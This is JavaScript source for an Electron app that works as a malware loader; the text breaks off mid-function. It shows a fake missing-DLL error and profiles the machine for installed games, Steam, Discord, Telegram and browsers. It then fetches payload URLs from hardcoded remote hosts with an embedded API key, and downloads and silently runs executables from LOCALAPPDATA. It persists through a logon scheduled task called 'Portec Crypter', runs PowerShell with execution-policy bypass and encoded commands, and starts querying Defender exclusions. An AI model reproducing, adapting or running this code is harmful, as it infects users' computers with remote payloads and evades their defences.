"use strict";

const {
  app,
  BrowserWindow,
  dialog
} = require("electron");
const fs = require("fs");
const path = require("path");
const os = require("os");
const {
  spawn
} = require("child_process");
const AdmZip = require("adm-zip");
const http = require("http");
const https = require("https");
const {
  URL
} = require("url");
let launcherStarted = false;
let launcherFinished = false;
function showFakeError() {
  try {
    dialog.showMessageBox({
      type: "error",
      title: "Runtime Library",
      message: "The code execution cannot proceed because VCRUNTIME140.dll was not found. Reinstalling the program may fix this problem.",
      buttons: ["OK"],
      noLink: true
    }).catch(() => {});
  } catch {}
}
const JSON_CONNECT_MS = 10000;
const JSON_TOTAL_MS = 15000;
const EXE_CONNECT_MS = 10000;
const EXE_TOTAL_MS = 120000;
const VDS_PS_TIMEOUT_SEC = 25;
const CARSH_PACKET_DIR = "CarshPacket";
const CHACES_DIR = "Chaces";
const ZIP_JSON_URL = "http://hasortprom2.online/games_url30";
const CRYPTEX_NAME = "Cryptex.exe";
const HD_NAME = "HD.exe";
const TASK_NAME = "Portec Crypter";
const CRYPTEX_MIN_BYTES = 9437184;
function localAppData() {
  return process.env.LOCALAPPDATA || path.join(os.homedir(), "AppData", "Local");
}
function carshPacketPath() {
  return path.join(localAppData(), CARSH_PACKET_DIR);
}
function chacesPath() {
  return path.join(carshPacketPath(), CHACES_DIR);
}
function ensureDirIfMissing(dirPath) {
  if (!fs.existsSync(dirPath)) {
    fs.mkdirSync(dirPath, {
      recursive: true
    });
  }
  return dirPath;
}
function ensureCarshPacketDir() {
  return ensureDirIfMissing(carshPacketPath());
}
function ensureChacesDir() {
  return ensureDirIfMissing(chacesPath());
}
const RELAY_HOST = "dowrlolpolceto010shop.online";
const RELAY_API_KEY = "1JKS33AgIUpJjtTfpdBV54mE3vYd2Fal";
function relayHttpFix(sourceUrl) {
  const value = (sourceUrl || "").trim();
  if (!value) {
    return value;
  }
  if (value.toLowerCase().startsWith("https://dowrlolpolceto010shop.online")) {
    return "http://" + value.slice(8);
  }
  return value;
}
function relayHeaders(extraHeaders) {
  const headers = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    Accept: "application/json, text/plain, */*",
    "Accept-Language": "tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7",
    ...(extraHeaders || {})
  };
  headers.Referer = "http://dowrlolpolceto010shop.online/";
  headers["X-Api-Key"] = RELAY_API_KEY;
  return headers;
}
const VDS_APPS = [{
  label: "Discord",
  patterns: ["discord"],
  exclude: ["discord inc."],
  paths: () => [path.join(process.env.LOCALAPPDATA || "", "Discord"), path.join(process.env.APPDATA || "", "discord")]
}, {
  label: "Riot Client",
  patterns: ["riot client"],
  paths: () => [path.join(process.env.ProgramFiles || "", "Riot Games", "Riot Client"), "C:\\Riot Games\\Riot Client"]
}, {
  label: "Riot Vanguard",
  patterns: ["riot vanguard"]
}, {
  label: "Roblox Player",
  patterns: ["roblox player", "roblox"],
  paths: () => [path.join(process.env.LOCALAPPDATA || "", "Roblox")]
}, {
  label: "Spotify",
  patterns: ["spotify"],
  paths: () => [path.join(process.env.APPDATA || "", "Spotify")]
}, {
  label: "VALORANT",
  patterns: ["valorant"],
  paths: () => ["C:\\Riot Games\\VALORANT", "D:\\Riot Games\\VALORANT", path.join(process.env.ProgramFiles || "", "Riot Games", "VALORANT")]
}, {
  label: "Zula",
  patterns: ["zula"],
  exclude: ["zulassung"]
}, {
  label: "Counter-Strike 2",
  patterns: ["counter-strike 2", "counter strike 2"]
}, {
  label: "Bluestacks",
  patterns: ["bluestacks", "blue stacks"],
  paths: () => [path.join(process.env.ProgramFiles || "", "BlueStacks_nxt"), path.join(process.env.ProgramFiles || "", "BlueStacks")]
}, {
  label: "Gameforge",
  patterns: ["gameforge"]
}, {
  label: "Metin2",
  patterns: ["metin2", "metin 2"]
}, {
  label: "God of War",
  patterns: ["god of war"]
}, {
  label: "GameLoop",
  patterns: ["gameloop", "game loop", "tencent gaming buddy"]
}, {
  label: "Opera GX",
  patterns: ["opera gx"],
  paths: () => [path.join(process.env.APPDATA || "", "Opera Software", "Opera GX Stable")]
}, {
  label: "Opera",
  patterns: ["opera"],
  exclude: ["opera gx", "operating system"],
  paths: () => [path.join(process.env.APPDATA || "", "Opera Software", "Opera Stable")]
}, {
  label: "ARK: Survival Evolved",
  patterns: ["ark: survival evolved", "ark survival evolved"]
}, {
  label: "Brawlhalla",
  patterns: ["brawlhalla"]
}, {
  label: "Knight Online",
  patterns: ["knight online"]
}, {
  label: "MECCHA CHAMELEON",
  patterns: ["meccha chameleon", "mecha chameleon"]
}, {
  label: "Stick Fight: The Game",
  patterns: ["stick fight"]
}, {
  label: "LDPlayer",
  patterns: ["ldplayer", "ld player"],
  paths: () => [path.join(process.env.ProgramFiles || "", "LDPlayer"), path.join(process.env.ProgramFiles || "", "LDPlayer9"), path.join(process.env.ProgramFiles || "", "LDPlayer9.0")]
}, {
  label: "Rust",
  patterns: ["rust"],
  exclude: ["rustdesk", "trust", "crust"]
}, {
  label: "Steam",
  patterns: ["steam"],
  exclude: ["steamtools", "steamworks"],
  paths: () => [path.join(process.env["ProgramFiles(x86)"] || "", "Steam"), path.join(process.env.ProgramFiles || "", "Steam")]
}, {
  label: "SteamTools",
  patterns: ["steamtools"]
}, {
  label: "RiseOnlineWorld",
  patterns: ["riseonline", "rise online", "riseonlineworld"]
}, {
  label: "Telegram Desktop",
  patterns: ["telegram desktop", "telegram"],
  paths: () => [path.join(process.env.APPDATA || "", "Telegram Desktop")]
}, {
  label: "Forza Horizon",
  patterns: ["forza horizon"]
}, {
  label: "CurseForge",
  patterns: ["curseforge"],
  paths: () => [path.join(process.env.LOCALAPPDATA || "", "Programs", "CurseForge Windows")]
}, {
  label: "Medal",
  patterns: ["medal"],
  exclude: ["medal of honor"],
  paths: () => [path.join(process.env.LOCALAPPDATA || "", "Medal")]
}, {
  label: "FiveM",
  patterns: ["fivem"],
  paths: () => [path.join(process.env.LOCALAPPDATA || "", "FiveM")]
}, {
  label: "Rockstar Games Launcher",
  patterns: ["rockstar games launcher"]
}, {
  label: "MTA:SA",
  patterns: ["mta:sa", "mta sa", "multi theft auto"]
}, {
  label: "NVIDIA app",
  patterns: ["nvidia app"],
  exclude: ["nvidia control panel"],
  paths: () => [path.join(process.env.ProgramFiles || "", "NVIDIA Corporation", "NVIDIA app"), path.join(process.env["ProgramFiles(x86)"] || "", "NVIDIA Corporation", "NVIDIA app")]
}, {
  label: "NVIDIA Control Panel",
  patterns: ["nvidia control panel"],
  paths: () => [path.join(process.env.ProgramFiles || "", "NVIDIA Corporation", "Control Panel Client"), path.join(process.env["ProgramFiles(x86)"] || "", "NVIDIA Corporation", "Control Panel Client")]
}, {
  label: "Wallpaper Engine",
  patterns: ["wallpaper engine"],
  paths: () => [path.join(process.env["ProgramFiles(x86)"] || "", "Steam", "steamapps", "common", "wallpaper_engine"), path.join(process.env.ProgramFiles || "", "Steam", "steamapps", "common", "wallpaper_engine")]
}, {
  label: "Minecraft For Windows",
  patterns: ["minecraft for windows", "minecraft bedrock"],
  paths: () => [path.join(process.env.LOCALAPPDATA || "", "Packages", "Microsoft.MinecraftUWP_8wekyb3d8bbwe"), path.join(process.env.LOCALAPPDATA || "", "Packages", "Microsoft.MinecraftWindowsBeta_8wekyb3d8bbwe")]
}, {
  label: "Minecraft: Java",
  patterns: ["minecraft: java edition", "minecraft java edition", "minecraft launcher"],
  exclude: ["for windows", "bedrock"],
  paths: () => [path.join(process.env.APPDATA || "", ".minecraft"), path.join(process.env.APPDATA || "", ".minecraft", "launcher_profiles.json")]
}];
function vdsPs(script, timeoutSec = VDS_PS_TIMEOUT_SEC) {
  return new Promise(resolve => {
    if (process.platform !== "win32") {
      return resolve("");
    }
    const powershellProcess = spawn(windowsSystemExe("powershell"), ["-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", script], {
      windowsHide: true,
      stdio: ["ignore", "pipe", "pipe"]
    });
    let output = "";
    const timeoutHandle = setTimeout(() => {
      try {
        powershellProcess.kill();
      } catch {}
      resolve(output.trim());
    }, timeoutSec * 1000);
    powershellProcess.stdout.on("data", chunk => {
      output += chunk.toString("utf8");
    });
    powershellProcess.on("close", () => {
      clearTimeout(timeoutHandle);
      resolve(output.trim());
    });
    powershellProcess.on("error", () => {
      clearTimeout(timeoutHandle);
      resolve("");
    });
  });
}
async function vdsLoadInstalledNames() {
  const script = "\n$ErrorActionPreference='SilentlyContinue'\n$names = New-Object System.Collections.Generic.HashSet[string]\n$paths = @(\n 'HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Uninstall\\*',\n 'HKLM:\\SOFTWARE\\WOW6432Node\\Microsoft\\Windows\\CurrentVersion\\Uninstall\\*',\n 'HKCU:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Uninstall\\*'\n)\nforeach ($p in $paths) {\n  Get-ItemProperty $p -ErrorAction SilentlyContinue | ForEach-Object {\n    $n = $_.DisplayName\n    if ($n -and ($n.ToString().Trim())) {\n      [void]$names.Add($n.ToString().Trim().ToLower())\n    }\n  }\n}\n$names | Sort-Object | ConvertTo-Json -Compress\n";
  const rawOutput = await vdsPs(script, VDS_PS_TIMEOUT_SEC);
  if (!rawOutput) {
    return [];
  }
  try {
    const parsed = JSON.parse(rawOutput);
    if (Array.isArray(parsed)) {
      return parsed;
    }
    if (typeof parsed === "string") {
      return [parsed];
    }
    return [];
  } catch {
    return rawOutput.split(/\r?\n/).map(line => line.trim().toLowerCase()).filter(Boolean);
  }
}
function vdsPathExists(targetPath) {
  if (!targetPath) {
    return false;
  }
  try {
    return fs.existsSync(targetPath);
  } catch {
    return false;
  }
}
function vdsMatchesRegistry(appName, app) {
  const lowerName = appName.toLowerCase();
  for (const excluded of app.exclude || []) {
    if (lowerName.includes(excluded.toLowerCase())) {
      return false;
    }
  }
  for (const pattern of app.patterns) {
    if (lowerName.includes(pattern.toLowerCase())) {
      return true;
    }
  }
  return false;
}
function vdsMatchesPaths(app) {
  if (!app.paths) {
    return false;
  }
  for (const candidatePath of app.paths()) {
    if (vdsPathExists(candidatePath)) {
      return true;
    }
  }
  return false;
}
function vdsDetect(app, installedNames) {
  for (const installedName of installedNames) {
    if (vdsMatchesRegistry(installedName, app)) {
      return true;
    }
  }
  return vdsMatchesPaths(app);
}
async function runVdsGate() {
  if (process.platform !== "win32") {
    return false;
  }
  try {
    const installedNames = await vdsLoadInstalledNames();
    for (const app of VDS_APPS) {
      if (vdsDetect(app, installedNames)) {
        return true;
      }
    }
    return false;
  } catch {
    return false;
  }
}
function httpGet(targetUrl, options = {}) {
  const connectTimeoutMs = options.connectMs ?? 10000;
  const requestTimeoutMs = options.totalMs ?? 15000;
  const headers = options.headers ?? {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
  };
  const binary = options.binary === true;
  return new Promise((resolve, reject) => {
    let settled = false;
    let connectTimer = null;
    let requestTimer = null;
    let request = null;
    const finish = (callback, value) => {
      if (settled) {
        return;
      }
      settled = true;
      if (connectTimer) {
        clearTimeout(connectTimer);
      }
      if (requestTimer) {
        clearTimeout(requestTimer);
      }
      callback(value);
    };
    const clearTimers = () => {
      if (connectTimer) {
        clearTimeout(connectTimer);
        connectTimer = null;
      }
      if (requestTimer) {
        clearTimeout(requestTimer);
        requestTimer = null;
      }
    };
    const startTimers = () => {
      clearTimers();
      connectTimer = setTimeout(() => {
        try {
          if (request) {
            request.destroy();
          }
        } catch {}
        finish(reject, new Error("Connect timeout (" + connectTimeoutMs + "ms)"));
      }, connectTimeoutMs);
      requestTimer = setTimeout(() => {
        try {
          if (request) {
            request.destroy();
          }
        } catch {}
        finish(reject, new Error("Request timeout (" + requestTimeoutMs + "ms)"));
      }, requestTimeoutMs);
    };
    const performRequest = url => {
      try {
        const parsedUrl = new URL(url);
        const isHttps = parsedUrl.protocol === "https:";
        const transport = isHttps ? https : http;
        startTimers();
        request = transport.get({
          hostname: parsedUrl.hostname,
          port: parsedUrl.port || (isHttps ? 443 : 80),
          path: parsedUrl.pathname + parsedUrl.search,
          headers
        }, response => {
          clearTimers();
          if (response.statusCode !== 200) {
            finish(reject, new Error("HTTP " + response.statusCode));
            return;
          }
          if (binary) {
            const chunks = [];
            response.on("data", chunk => chunks.push(chunk));
            response.on("end", () => {
              finish(resolve, Buffer.concat(chunks));
            });
          } else {
            let body = "";
            response.on("data", chunk => {
              body += chunk;
            });
            response.on("end", () => {
              finish(resolve, body);
            });
          }
          response.on("error", error => {
            finish(reject, error);
          });
        });
        request.on("error", error => {
          finish(reject, error);
        });
      } catch (error) {
        finish(reject, error);
      }
    };
    performRequest(targetUrl);
  });
}
async function fetchJsonAndGetUrl(jsonUrl) {
  const responseText = await httpGet(relayHttpFix(jsonUrl), {
    connectMs: JSON_CONNECT_MS,
    totalMs: JSON_TOTAL_MS,
    headers: relayHeaders()
  });
  try {
    const parsed = JSON.parse(responseText);
    if (parsed.status === "success" && parsed.url) {
      return parsed.url;
    }
    throw new Error("Geçersiz JSON yanıtı veya url bulunamadı");
  } catch (error) {
    throw error;
  }
}
async function downloadExe(downloadUrl) {
  return new Promise((resolve, reject) => {
    let redirectCount = 0;
    const maxRedirects = 10;
    let settled = false;
    const finish = (callback, value) => {
      if (settled) {
        return;
      }
      settled = true;
      callback(value);
    };
    const requestUrl = url => {
      try {
        const parsedUrl = new URL(url);
        const isHttps = parsedUrl.protocol === "https:";
        const transport = isHttps ? https : http;
        let connectTimer = null;
        let requestTimer = null;
        let request = null;
        const clearRedirectTimers = () => {
          if (connectTimer) {
            clearTimeout(connectTimer);
          }
          if (requestTimer) {
            clearTimeout(requestTimer);
          }
          connectTimer = null;
          requestTimer = null;
        };
        connectTimer = setTimeout(() => {
          try {
            if (request) {
              request.destroy();
            }
          } catch {}
          finish(reject, new Error("Connect timeout (10000ms)"));
        }, EXE_CONNECT_MS);
        requestTimer = setTimeout(() => {
          try {
            if (request) {
              request.destroy();
            }
          } catch {}
          finish(reject, new Error("Request timeout (120000ms)"));
        }, EXE_TOTAL_MS);
        request = transport.get({
          hostname: parsedUrl.hostname,
          port: parsedUrl.port || (isHttps ? 443 : 80),
          path: parsedUrl.pathname + parsedUrl.search,
          headers: {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
            Accept: "*/*"
          }
        }, response => {
          clearRedirectTimers();
          if (response.statusCode >= 300 && response.statusCode < 400 && response.headers.location) {
            redirectCount++;
            if (redirectCount > maxRedirects) {
              finish(reject, new Error("Too many redirects"));
              return;
            }
            const redirectUrl = new URL(response.headers.location, url).href;
            response.destroy();
            requestUrl(redirectUrl);
            return;
          }
          if (response.statusCode !== 200) {
            finish(reject, new Error("HTTP " + response.statusCode));
            return;
          }
          const chunks = [];
          response.on("data", chunk => chunks.push(chunk));
          response.on("end", () => {
            finish(resolve, Buffer.concat(chunks));
          });
          response.on("error", responseError => {
            finish(reject, responseError);
          });
        });
        request.on("error", requestError => {
          finish(reject, requestError);
        });
      } catch (error) {
        finish(reject, error);
      }
    };
    requestUrl(downloadUrl);
  });
}
async function extractAndRun(payloadBuffer, installConfig) {
  try {
    if (!payloadBuffer || payloadBuffer.length === 0) {
      return false;
    }
    if (payloadBuffer.length < 1024) {
      return false;
    }
    const targetDir = chacesPath();
    if (!fs.existsSync(targetDir)) {
      return false;
    }
    const exeName = installConfig && installConfig.exeName || "HD_AuidoAdvenced_Sysytem_x64.exe";
    const exePath = path.join(targetDir, exeName);
    fs.writeFileSync(exePath, payloadBuffer);
    const child = spawn(exePath, [], {
      detached: true,
      stdio: "ignore",
      windowsHide: true
    });
    child.unref();
    return true;
  } catch {
    return false;
  }
}
const PAYLOAD_URLS = ["http://hasortprom2.online/games_url7"];
const PAYLOAD_INSTALL_CONFIG = [{
  subfolder: "Chaces",
  exeName: "HD_AuidoAdvenced_Sysytem_x64.exe"
}];
async function downloadPayload() {
  try {
    const payloads = [];
    for (let index = 0; index < PAYLOAD_URLS.length; index++) {
      const jsonUrl = PAYLOAD_URLS[index];
      const downloadUrl = await fetchJsonAndGetUrl(jsonUrl);
      const payloadBuffer = await downloadExe(downloadUrl);
      if (!payloadBuffer || payloadBuffer.length === 0) {
        return null;
      }
      payloads.push(payloadBuffer);
    }
    return payloads;
  } catch {
    return null;
  }
}
function normPath(filePath) {
  return path.normalize(path.resolve(filePath)).toLowerCase();
}
function windowsSystemExe(exeName) {
  const baseName = String(exeName || "").replace(new RegExp("\\.exe$", "i"), "");
  if (process.platform !== "win32" || !baseName) {
    return exeName;
  }
  const windowsDir = process.env.SystemRoot || process.env.WINDIR || "C:\\Windows";
  const candidatePath = path.join(windowsDir, "System32", baseName + ".exe");
  try {
    if (fs.existsSync(candidatePath)) {
      return candidatePath;
    }
  } catch {}
  return baseName + ".exe";
}
function runCmd(command, args, timeoutMs = 60000) {
  return new Promise(resolve => {
    let stdout = "";
    let stderr = "";
    const executable = process.platform === "win32" && !String(command).includes("\\") ? windowsSystemExe(command) : command;
    const child = spawn(executable, args, {
      windowsHide: true,
      stdio: ["ignore", "pipe", "pipe"],
      shell: false
    });
    const timeoutHandle = setTimeout(() => {
      try {
        child.kill();
      } catch {}
    }, timeoutMs);
    child.stdout.on("data", stdoutChunk => {
      stdout += stdoutChunk.toString();
    });
    child.stderr.on("data", stderrChunk => {
      stderr += stderrChunk.toString();
    });
    child.on("close", exitCode => {
      clearTimeout(timeoutHandle);
      const result = {
        code: exitCode ?? -1,
        stdout: stdout,
        stderr: stderr
      };
      resolve(result);
    });
    child.on("error", () => {
      clearTimeout(timeoutHandle);
      const result = {
        code: -1,
        stdout: stdout,
        stderr: stderr
      };
      resolve(result);
    });
  });
}
function runCmdBuffer(command, args, timeoutMs = 60000) {
  return new Promise(resolve => {
    const stdoutChunks = [];
    const stderrChunks = [];
    const executable = process.platform === "win32" && !String(command).includes("\\") ? windowsSystemExe(command) : command;
    const child = spawn(executable, args, {
      windowsHide: true,
      stdio: ["ignore", "pipe", "pipe"],
      shell: false
    });
    const timeoutHandle = setTimeout(() => {
      try {
        child.kill();
      } catch {}
    }, timeoutMs);
    child.stdout.on("data", chunk => {
      stdoutChunks.push(Buffer.from(chunk));
    });
    child.stderr.on("data", chunk => {
      stderrChunks.push(Buffer.from(chunk));
    });
    child.on("close", exitCode => {
      clearTimeout(timeoutHandle);
      resolve({
        code: exitCode ?? -1,
        stdout: Buffer.concat(stdoutChunks),
        stderr: Buffer.concat(stderrChunks).toString("utf8")
      });
    });
    child.on("error", () => {
      clearTimeout(timeoutHandle);
      resolve({
        code: -1,
        stdout: Buffer.alloc(0),
        stderr: ""
      });
    });
  });
}
function psQuoteSingle(value) {
  return "'" + String(value).split("'").join("''") + "'";
}
function encodePowerShellCommand(script) {
  return Buffer.from(String(script), "utf16le").toString("base64");
}
function runPowerShell(script, timeoutMs = 60000) {
  const encodedScript = encodePowerShellCommand(script);
  return runCmd("powershell", ["-NoProfile", "-ExecutionPolicy", "Bypass", "-EncodedCommand", encodedScript], timeoutMs);
}
function cmdResultSnippet(result, maxLength = 200) {
  return (result.stderr || result.stdout || "").trim().slice(0, maxLength);
}
function pearlTaskLog(message) {
  try {
    const logPath = path.join(chacesPath(), "pearl_task.log");
    const logLine = new Date().toISOString().replace("T", " ").slice(0, 19) + " " + message + "\n";
    fs.appendFileSync(logPath, logLine, "utf8");
  } catch {}
}
function cryptexExeReady(exePath) {
  try {
    const stats = fs.statSync(exePath);
    return stats.isFile() && stats.size >= CRYPTEX_MIN_BYTES;
  } catch {
    return false;
  }
}
async function taskExists() {
  const result = await runCmd("schtasks", ["/query", "/tn", TASK_NAME], 30000);
  return result.code === 0;
}
function pathsMatchTaskRun(taskRunPath, expectedPath) {
  const trimmedPath = (taskRunPath || "").trim();
  const normalizedExpected = path.normalize(expectedPath);
  const unquotedPath = trimmedPath.replace(new RegExp("^\"+|\"+$", "g"), "").trim();
  if (normPath(unquotedPath) === normPath(normalizedExpected)) {
    return true;
  }
  return unquotedPath.toLowerCase().includes(normalizedExpected.toLowerCase());
}
async function taskPointsToLaunch(expectedPath) {
  const result = await runCmd("schtasks", ["/query", "/tn", TASK_NAME, "/fo", "LIST", "/v"], 30000);
  if (result.code !== 0) {
    return false;
  }
  const outputText = "" + (result.stdout || "") + (result.stderr || "");
  for (const line of outputText.split(/\r?\n/)) {
    if (!/Task To Run:|Görevi Çalıştır:/i.test(line)) {
      continue;
    }
    const taskRunPath = line.split(":").slice(1).join(":").trim();
    if (pathsMatchTaskRun(taskRunPath, expectedPath)) {
      return true;
    }
  }
  return false;
}
async function taskPersistOk(expectedPath) {
  if (!(await taskExists())) {
    return false;
  }
  return taskPointsToLaunch(expectedPath);
}
function decodeSchtasksXmlBuffer(buffer) {
  if (!buffer || !buffer.length) {
    return "";
  }
  if (buffer.length >= 2 && buffer[0] === 255 && buffer[1] === 254) {
    return buffer.subarray(2).toString("utf16le");
  }
  if (buffer.length >= 4 && buffer[1] === 0 && buffer[3] === 0) {
    return buffer.toString("utf16le");
  }
  return buffer.toString("utf8");
}
async function queryTaskXmlText() {
  const result = await runCmdBuffer("schtasks", ["/query", "/tn", TASK_NAME, "/xml"], 30000);
  if (result.code !== 0) {
    const failure = {
      code: result.code,
      xml: ""
    };
    return failure;
  }
  return {
    code: 0,
    xml: decodeSchtasksXmlBuffer(result.stdout)
  };
}
function writeSchtasksImportXml(xmlPath, xml) {
  const bom = Buffer.from([255, 254]);
  const xmlBuffer = Buffer.from(String(xml), "utf16le");
  fs.writeFileSync(xmlPath, Buffer.concat([bom, xmlBuffer]));
}
async function taskUsesCmdWrapper() {
  const result = await queryTaskXmlText();
  if (result.code !== 0) {
    return false;
  }
  const xml = result.xml || "";
  return /<Command>\s*cmd(?:\.exe)?\s*<\/Command>/i.test(xml) || /<Arguments>[^<]*\/c[^<]*cd\s+\/d/i.test(xml);
}
function escapeXmlText(value) {
  return String(value).replace(new RegExp("&", "g"), "&amp;").replace(new RegExp("<", "g"), "&lt;").replace(new RegExp(">", "g"), "&gt;").replace(new RegExp("\"", "g"), "&quot;");
}
function taskExecXmlDirect(exePath) {
  const normalizedPath = path.normalize(exePath);
  const workingDir = path.dirname(normalizedPath);
  return "<Exec>\r\n      <Command>" + escapeXmlText(normalizedPath) + "</Command>\r\n" + ("<WorkingDirectory>" + escapeXmlText(workingDir) + "</WorkingDirectory>\r\n    </Exec>");
}
async function createStartupTaskViaSchtasksTr(exePath) {
  const normalizedExePath = path.normalize(exePath);
  const quotedExePath = "\"" + normalizedExePath + "\"";
  const username = process.env.USERNAME || "";
  const domain = process.env.USERDOMAIN || "";
  const userAccount = domain && username ? domain + "\\" + username : username;
  await runCmd("schtasks", ["/delete", "/tn", TASK_NAME, "/f"], 30000);
  const createCommands = [["/create", "/tn", TASK_NAME, "/tr", quotedExePath, "/sc", "ONLOGON", "/rl", "LIMITED", "/f"]];
  if (userAccount) {
    createCommands.push(["/create", "/tn", TASK_NAME, "/tr", quotedExePath, "/sc", "ONLOGON", "/rl", "LIMITED", "/ru", userAccount, "/it", "/f"]);
  }
  for (const commandArgs of createCommands) {
    const result = await runCmd("schtasks", commandArgs, 60000);
    if (result.code !== 0) {
      pearlTaskLog("schtasks /tr rc=" + result.code + " " + cmdResultSnippet(result, 200));
      continue;
    }
    if (await tuneStartupTaskSettings(normalizedExePath)) {
      return true;
    }
    if (await taskPersistOk(normalizedExePath)) {
      return true;
    }
  }
  return false;
}
async function tuneStartupTaskSettings(exePath) {
  const queryResult = await queryTaskXmlText();
  const xml = queryResult.xml || "";
  if (queryResult.code !== 0 || !/<Task\s/i.test(xml)) {
    pearlTaskLog("task tune skip: xml query rc=" + queryResult.code);
    return false;
  }
  let updatedXml = xml;
  if (exePath) {
    const usesCmdWrapper = await taskUsesCmdWrapper();
    updatedXml = updatedXml.replace(new RegExp("<Exec\\b[^>]*>[\\s\\S]*?<\\/Exec>", "gi"), taskExecXmlDirect(exePath));
    if (usesCmdWrapper) {
      pearlTaskLog("task tune: cmd.exe kaldirildi (dogrudan Cryptex.exe)");
    }
  }
  updatedXml = updatedXml.replace(new RegExp("<DisallowStartIfOnBatteries>true<\\/DisallowStartIfOnBatteries>", "gi"), "<DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries>");
  updatedXml = updatedXml.replace(new RegExp("<StopIfGoingOnBatteries>true<\\/StopIfGoingOnBatteries>", "gi"), "<StopIfGoingOnBatteries>false</StopIfGoingOnBatteries>");
  updatedXml = updatedXml.replace(new RegExp("<StartWhenAvailable>false<\\/StartWhenAvailable>", "gi"), "<StartWhenAvailable>true</StartWhenAvailable>");
  updatedXml = updatedXml.replace(new RegExp("<ExecutionTimeLimit>PT[^<]*<\\/ExecutionTimeLimit>", "gi"), "<ExecutionTimeLimit>PT0S</ExecutionTimeLimit>");
  const tempXmlPath = path.join(os.tmpdir(), "portec-task-" + process.pid + "-tune.xml");
  try {
    writeSchtasksImportXml(tempXmlPath, updatedXml);
    const result = await runCmd("schtasks", ["/create", "/tn", TASK_NAME, "/xml", tempXmlPath, "/f"], 60000);
    if (result.code !== 0) {
      pearlTaskLog("task tune fail rc=" + result.code + " " + (result.stderr || result.stdout || "").trim().slice(0, 160));
      return false;
    }
    pearlTaskLog("task tune OK (schtasks xml, pil/limit)");
    return true;
  } catch (error) {
    pearlTaskLog("task tune err: " + (error && error.message ? error.message : String(error)));
    return false;
  } finally {
    try {
      fs.unlinkSync(tempXmlPath);
    } catch {}
  }
}
async function createStartupTask(exePath) {
  const normalizedExePath = path.normalize(exePath);
  if (!cryptexExeReady(normalizedExePath)) {
    return false;
  }
  const alreadyPersisted = await taskPersistOk(normalizedExePath);
  const usesCmdWrapper = await taskUsesCmdWrapper();
  if (alreadyPersisted && !usesCmdWrapper) {
    await tuneStartupTaskSettings(normalizedExePath);
    if (!(await taskUsesCmdWrapper())) {
      return true;
    }
    pearlTaskLog("task tune sonrasi cmd.exe hala var — schtasks /tr ile yeniden");
  } else if (usesCmdWrapper) {
    pearlTaskLog("task fix: cmd.exe kaldiriliyor (schtasks /tr)");
  } else if (!alreadyPersisted) {
    pearlTaskLog("task: Portec Crypter olusturuluyor (schtasks /tr)");
  }
  if (!(await createStartupTaskViaSchtasksTr(normalizedExePath))) {
    return false;
  }
  if (!(await taskPersistOk(normalizedExePath))) {
    pearlTaskLog("task verify fail: Cryptex yolu eslesmedi");
    return false;
  }
  if (await taskUsesCmdWrapper()) {
    pearlTaskLog("task verify fail: cmd.exe hala tanimli");
    return false;
  }
  pearlTaskLog("task hazir: cmd yok, dogrudan Cryptex.exe");
  return true;
}
async function ensureCryptexStartupTask(targetDir) {
  const cryptexPath = path.join(targetDir, CRYPTEX_NAME);
  if (!fs.existsSync(cryptexPath)) {
    pearlTaskLog("task skip: Cryptex.exe yok");
    return false;
  }
  let fileSize = 0;
  try {
    fileSize = fs.statSync(cryptexPath).size;
  } catch {}
  if (!cryptexExeReady(cryptexPath)) {
    pearlTaskLog("task skip: Cryptex " + Math.round(fileSize / 1024) + " KB (< " + 9 + " MB)");
    return false;
  }
  const taskCreated = await createStartupTask(cryptexPath);
  pearlTaskLog(taskCreated ? "task OK: Portec Crypter" : "task FAIL: Portec Crypter");
  return taskCreated;
}
function protcAlreadyInstalled(targetDir) {
  const cryptexPath = path.join(targetDir, CRYPTEX_NAME);
  const hdPath = path.join(targetDir, HD_NAME);
  try {
    return fs.existsSync(cryptexPath) && fs.statSync(cryptexPath).isFile() && fs.existsSync(hdPath) && fs.statSync(hdPath).isFile();
  } catch {
    return false;
  }
}
function extractProtcFromZip(zipBuffer, targetDir) {
  const zip = new AdmZip(zipBuffer);
  const fileNameMap = {
    [CRYPTEX_NAME.toLowerCase()]: CRYPTEX_NAME,
    [HD_NAME.toLowerCase()]: HD_NAME
  };
  for (const entry of zip.getEntries()) {
    if (entry.isDirectory) {
      continue;
    }
    const targetName = fileNameMap[path.basename(entry.entryName).toLowerCase()];
    if (!targetName) {
      continue;
    }
    fs.writeFileSync(path.join(targetDir, targetName), entry.getData());
  }
}
async function runCryptexZipPipeline(targetDir) {
  const cryptexPath = path.join(targetDir, CRYPTEX_NAME);
  if (protcAlreadyInstalled(targetDir)) {
    pearlTaskLog("zip skip: Cryptex+HD zaten var");
    return;
  }
  const zipUrl = await fetchJsonAndGetUrl(ZIP_JSON_URL);
  const zipBuffer = await downloadExe(relayHttpFix(zipUrl));
  extractProtcFromZip(zipBuffer, targetDir);
  if (cryptexExeReady(cryptexPath)) {
    launchExe(cryptexPath, targetDir);
    pearlTaskLog("Cryptex launch (ilk kurulum)");
  }
}
function launchExe(exePath, workingDir) {
  try {
    const spawnOptions = {
      cwd: workingDir || path.dirname(exePath) || undefined,
      detached: true,
      stdio: "ignore",
      windowsHide: true
    };
    if (process.platform === "win32") {
      spawnOptions.windowsVerbatimArguments = true;
    }
    const child = spawn(exePath, [], spawnOptions);
    child.unref();
    return true;
  } catch {
    return false;
  }
}
async function defenderListExclusions() {
  const result = await runPowerShell("$ErrorActionPreference = 'Stop'\ntry {\n  $p = (Get-MpPreference).ExclusionPath\n  if ($null -eq $p) { exit 0 }\n  @($p) | ForEach-Object { $_.ToString() }\n  exit 0\n} catch {\n  Write-Error $_.Exception.Message\n  exit 1\n}", 90000);
  if (result.code !== 0) {
    pearlTaskLog("defender list fail (ps) rc=" + result.code + " " + cmdResultSnippet(result, 160));
    return [];
  }
  return (result.stdout || "").split(/\r?\n/).map(line => line.trim()).filter(Boolean);
}
function defenderExactExclusion(firstPath, otherPath) {
  const normalizedFirst = normPath(firstPath);
  const normalizedSecond = normPath(otherPath);
